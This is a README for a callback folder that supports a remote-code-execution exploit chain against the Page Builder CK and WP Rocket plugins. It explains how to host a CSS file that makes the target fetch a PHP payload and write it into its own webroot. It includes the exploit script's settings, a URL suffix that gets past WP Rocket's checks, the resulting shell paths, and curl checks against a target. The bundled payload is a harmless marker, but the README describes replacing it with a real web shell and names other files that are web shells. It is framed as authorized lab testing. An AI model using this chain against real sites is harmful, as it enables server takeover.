# my-callback

Static GitHub raw callback for the font-fetch exploit chain.

This folder provides the two files the target fetches:

- `font.css`: CSS with a `url(https://...)` entry pointing at the payload.
- `payload.php`: a non-destructive PHP marker by default.

GitHub only stores and serves these files. It does not execute PHP; the target
fetches the raw files and writes the payload to its own webroot.

## Files

| File | Purpose |
| --- | --- |
| `font.css.template` | Template used by the configuration script |
| `configure.py` | Writes `font.css` and `callback-info.txt` for your repository |
| `font.css` | Generated CSS that the target fetches |
| `payload.php` | Harmless `MY_CALLBACK_MARKER` test payload |
| `callback-info.txt` | Generated URLs and target-side write paths |
| `README.md` | This file |

## 1. Configure

From this folder:

```bash
python3 configure.py --user YOUR_GITHUB_USER --repo YOUR_REPO \
  --branch main --path my-callback
```

If the files are uploaded at the repository root, use `--path ""`. You can also
pass the complete raw folder URL:

```bash
python3 configure.py \
  --raw-base https://raw.githubusercontent.com/YOUR_GITHUB_USER/YOUR_REPO/refs/heads/main/my-callback
```

The script writes `font.css` and `callback-info.txt`. Check the printed values.

## 2. Upload

Upload at least these two files to the same folder in a **public** repository:

```text
font.css
payload.php
```

Keep the folder path used in `configure.py`. Private raw URLs require
authentication and will not work for the target. The `configure.py` and
template files are helpers and do not need to be uploaded, but keeping them
makes the repository self-documenting.

Test the raw URLs in a browser or with `curl` before using them:

```bash
curl -sS https://raw.githubusercontent.com/YOUR_USER/YOUR_REPO/refs/heads/main/my-callback/font.css
curl -sS https://raw.githubusercontent.com/YOUR_USER/YOUR_REPO/refs/heads/main/my-callback/payload.php
```

The `font.css` body must point at the payload's raw URL, not a local path.

## Page Builder CK (CVE-2026-56290)

In `jce2/pagebuilderck_fonts_save_rce.py` or the `jce3` copy, update:

```python
CALLBACK = "https://raw.githubusercontent.com/YOUR_USER/YOUR_REPO/refs/heads/main/my-callback"
SHELL_PATH = "media/com_pagebuilderck/gfonts/payload.php"
EXPECTED_TITLE = "MY_CALLBACK_MARKER"
```

The script requests `<CALLBACK>/font.css`; the component fetches the raw
`payload.php` and writes it to `SHELL_PATH`. Keep the payload filename and
`SHELL_PATH` consistent. The `font.css` `font-family` is `bb`, matching the
script's `fontname`.

The payload here is a marker, not a web shell. `EXPECTED_TITLE` is checked
against the response body as well as the title, so the marker confirms the
write. Replace `payload.php` with a real shell only in an authorized lab and
update `SHELL_PATH`/`EXPECTED_TITLE` accordingly.

## WP Rocket (CVE-2026-125812)

The same `font.css` can be used, but the beacon font URL needs a suffix that
passes WP Rocket's checks:

```text
https://raw.githubusercontent.com/YOUR_USER/YOUR_REPO/refs/heads/main/my-callback/font.css?x=//fonts.googleapis.com/css#x.woff2
```

The query supplies the required `//fonts.googleapis.com/css` substring; the
fragment supplies the `.woff2` extension. WP Rocket fetches the CSS and then
writes the payload to:

```text
wp-content/cache/fonts/<blog-id>/google-fonts/fonts/YOUR_USER/YOUR_REPO/refs/heads/main/my-callback/payload.php
```

`callback-info.txt` contains that path for blog ID 1. In the lab, the deep
fonts-cache path is web-accessible. Check it with:

```bash
curl -sS "http://TARGET/wp-content/cache/fonts/1/google-fonts/fonts/YOUR_USER/YOUR_REPO/refs/heads/main/my-callback/payload.php"
```

The response should be `MY_CALLBACK_MARKER`.

The WP Rocket tool currently supports the dynamic `--serve` callback. A
`--static-css` mode that accepts this exact URL, parses the CSS, computes the
deep path, and verifies `--expect MY_CALLBACK_MARKER` is not implemented yet.
Until then, the static folder is useful with the Page Builder CK script and for
manual WP Rocket testing; use `--serve` for the automated WP Rocket flow.

## Notes and limitations

- Use a dedicated public test repository. Do not put tokens, credentials, or
  private data in it.
- GitHub raw responses can be cached. Use a commit-specific raw URL or a new
  query string after updating the files.
- The CSS `url()` must be `https://`; the vulnerable CSS parser only matches
  HTTPS URLs.
- A public repository containing a real web shell is likely to be removed.
  Keep the harmless marker for testing and use an authorized host for real
  engagements. See GitHub's Acceptable Use Policies.
- The `fonts-main` files `fbi.php`, `v2/bhup2.php`, and `v3/bhup3.php` are real
  web shells. Do not run them outside an authorized lab. The `test/yes.php`
  chain is the harmless one.
- The Page Builder CK sink is a fixed component path. The WP Rocket sink is the
  fonts-cache path plus the CSS payload URL path; the two exploits do not use
  the same final shell location even though they share this folder.
